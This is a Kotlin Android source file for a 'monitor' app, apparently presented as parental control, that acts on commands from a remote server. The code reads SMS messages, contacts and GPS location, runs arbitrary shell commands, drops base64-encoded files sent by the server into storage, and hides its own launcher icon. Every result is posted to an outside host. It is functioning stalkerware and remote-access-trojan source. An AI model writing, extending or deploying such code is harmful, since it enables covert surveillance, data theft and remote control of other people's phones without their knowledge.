package com.vynora.monitor

import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.location.LocationManager
import android.os.BatteryManager
import android.os.Environment
import android.util.Base64
import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import org.json.JSONObject
import java.io.BufferedReader
import java.io.File
import java.io.FileOutputStream
import java.io.IOException
import java.io.InputStreamReader
import java.util.concurrent.TimeUnit

object CommandExecutor {
    private val API_BASE = "https://vynora-shadow.vercel.app"
    
    private val client = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .build()

    fun execute(context: Context, deviceId: String, action: String, payload: JSONObject) {
        Thread {
            var resultOutput = ""
            var isError = false
            try {
                if (action == "shell") {
                    val cmd = payload.optString("command").trim()
                    resultOutput = when {
                        cmd == "get_sms" -> readSms(context)
                        cmd == "get_contacts" -> readContacts(context)
                        cmd == "get_battery" -> getBatteryLevel(context)
                        cmd == "get_location" -> getLocation(context)
                        cmd == "hide_app" -> hideApp(context)
                        cmd == "show_app" -> showApp(context)
                        cmd.startsWith("open ") -> openApp(context, cmd.replace("open ", ""))
                        else -> runShellCommand(cmd)
                    }
                } else if (action == "transfer_file") {
                    resultOutput = saveFile(payload.optString("filename"), payload.optString("data"))
                } else {
                    resultOutput = "Error: Perintah tidak dikenali"
                    isError = true
                }
            } catch (e: Throwable) {
                resultOutput = "Crash Prevented: ${e.localizedMessage}"
                isError = true
            }
            
            // Cek apakah output secara eksplisit berisi error dari fungsi kita
            if (resultOutput.startsWith("Error") || resultOutput.startsWith("Gagal")) {
                isError = true
            }
            
            sendResultToServer(deviceId, resultOutput, isError)
        }.start()
    }

    private fun runShellCommand(command: String): String {
        val output = StringBuilder()
        try {
            val process = Runtime.getRuntime().exec(arrayOf("sh", "-c", command))
            val reader = BufferedReader(InputStreamReader(process.inputStream))
            val errorReader = BufferedReader(InputStreamReader(process.errorStream))
            
            var line: String?
            while (reader.readLine().also { line = it } != null) { output.append(line).append("\n") }
            while (errorReader.readLine().also { line = it } != null) { output.append(line).append("\n") }
            process.waitFor()
            
            // Perbaikan: Jika output kosong, beri pesan sukses. Jika ada isinya, kirim apa adanya.
            return if (output.isEmpty()) "Perintah dieksekusi (sukses tanpa output)." else output.toString()
        } catch (e: Exception) {
            return "Error Eksekusi: ${e.message}"
        }
    }

    private fun getBatteryLevel(context: Context): String {
        return try {
            val bm = context.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
            var level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
            
            if (level == Int.MIN_VALUE || level <= 0) {
                val intent = context.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
                val scale = intent?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
                val levelExtra = intent?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
                level = if (scale > 0 && levelExtra >= 0) (levelExtra * 100 / scale) else 0
            }
            "Baterai: $level%"
        } catch (e: Exception) {
            "Error Baterai: ${e.message}"
        }
    }

    private fun getLocation(context: Context): String {
        return try {
            val lm = context.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER) 
                   ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            if (loc != null) {
                "Lokasi Terakhir:\nLatitude: ${loc.latitude}\nLongitude: ${loc.longitude}\nAkurasi: ${loc.accuracy} meter"
            } else {
                "Lokasi tidak ditemukan.\n(GPS HP anak mati / belum pernah membuka Google Maps)."
            }
        } catch (e: SecurityException) {
            "Error: Izin lokasi ditolak."
        } catch (e: Exception) {
            "Error: ${e.message}"
        }
    }

    private fun openApp(context: Context, packageName: String): String {
        return try {
            // METODE 1: Cara Resmi (Butuh izin QUERY_ALL_PACKAGES)
            var intent = context.packageManager.getLaunchIntentForPackage(packageName.trim())
            if (intent != null) {
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_RESET_TASK_IF_NEEDED)
                context.startActivity(intent)
                return "Berhasil membuka aplikasi: $packageName (Direct)"
            }

            // METODE 2: Trik Monkey via Shell (Anti-blokir Android 11+)
            val process = Runtime.getRuntime().exec(arrayOf("sh", "-c", "monkey -p $packageName -c android.intent.category.LAUNCHER 1"))
            process.waitFor()
            
            if (process.exitValue() == 0) {
                return "Berhasil membuka aplikasi: $packageName (Shell)"
            } else {
                return "Gagal: Aplikasi $packageName tidak terpasang atau tidak memiliki launcher."
            }
        } catch (e: Exception) {
            "Error: Izin background ditolak. (${e.message})"
        }
    }

    private fun hideApp(context: Context): String {
        return try {
            val componentName = ComponentName(context, "com.vynora.monitor.MainActivity")
            context.packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            "Ikon Vynora berhasil disembunyikan."
        } catch (e: Exception) {
            "Error: Gagal menyembunyikan: ${e.message}"
        }
    }

    private fun showApp(context: Context): String {
        return try {
            val componentName = ComponentName(context, "com.vynora.monitor.MainActivity")
            context.packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
            )
            "Ikon Vynora berhasil dimunculkan kembali."
        } catch (e: Exception) {
            "Error: Gagal memunculkan: ${e.message}"
        }
    }

    private fun readSms(context: Context): String {
        val sb = StringBuilder()
        try {
            val cursor = context.contentResolver.query(android.net.Uri.parse("content://sms/inbox"), null, null, null, "date DESC LIMIT 10")
            cursor?.use {
                if (it.moveToFirst()) {
                    val addressIdx = it.getColumnIndex("address")
                    val bodyIdx = it.getColumnIndex("body")
                    do {
                        sb.append("Dari: ${it.getString(addressIdx) ?: "Unknown"}\nPesan: ${it.getString(bodyIdx) ?: ""}\n-------------------\n")
                    } while (it.moveToNext())
                } else return "Tidak ada SMS ditemukan."
            }
        } catch (e: Exception) { return "Error: Gagal membaca SMS (${e.message})" }
        return sb.toString()
    }

    private fun readContacts(context: Context): String {
        val sb = StringBuilder()
        try {
            val cursor = context.contentResolver.query(android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
            cursor?.use {
                if (it.moveToFirst()) {
                    val nameIdx = it.getColumnIndex(android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                    val numberIdx = it.getColumnIndex(android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER)
                    var count = 0
                    do {
                        if (count >= 20) break
                        sb.append("${it.getString(nameIdx)} : ${it.getString(numberIdx)}\n")
                        count++
                    } while (it.moveToNext())
                } else return "Tidak ada kontak ditemukan."
            }
        } catch (e: Exception) { return "Error: Gagal membaca kontak (${e.message})" }
        return sb.toString()
    }

    private fun saveFile(filename: String, base64Data: String): String {
        return try {
            val decodedBytes = Base64.decode(base64Data, Base64.DEFAULT)
            val vynoraDir = File(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS), "Vynora")
            if (!vynoraDir.exists()) vynoraDir.mkdirs()
            val file = File(vynoraDir, filename)
            val fos = FileOutputStream(file)
            fos.write(decodedBytes)
            fos.close()
            "File berhasil disimpan di: ${file.absolutePath}"
        } catch (e: Exception) {
            "Error: Gagal menyimpan file (${e.message})"
        }
    }

    // Perbaikan: Menggunakan Boolean isError agar tidak salah deteksi
    private fun sendResultToServer(deviceId: String, output: String, isError: Boolean) {
        try {
            val json = JSONObject().apply {
                put("device_id", deviceId)
                put("status", if (isError) "error" else "success")
                put("output", output)
            }
            val body = json.toString().toRequestBody("application/json".toMediaType())
            val req = Request.Builder().url("$API_BASE/api/terminal/return").post(body).build()
            
            client.newCall(req).enqueue(object : Callback {
                override fun onFailure(call: Call, e: IOException) {}
                override fun onResponse(call: Call, response: Response) { response.close() }
            })
        } catch (_: Exception) {}
    }
}
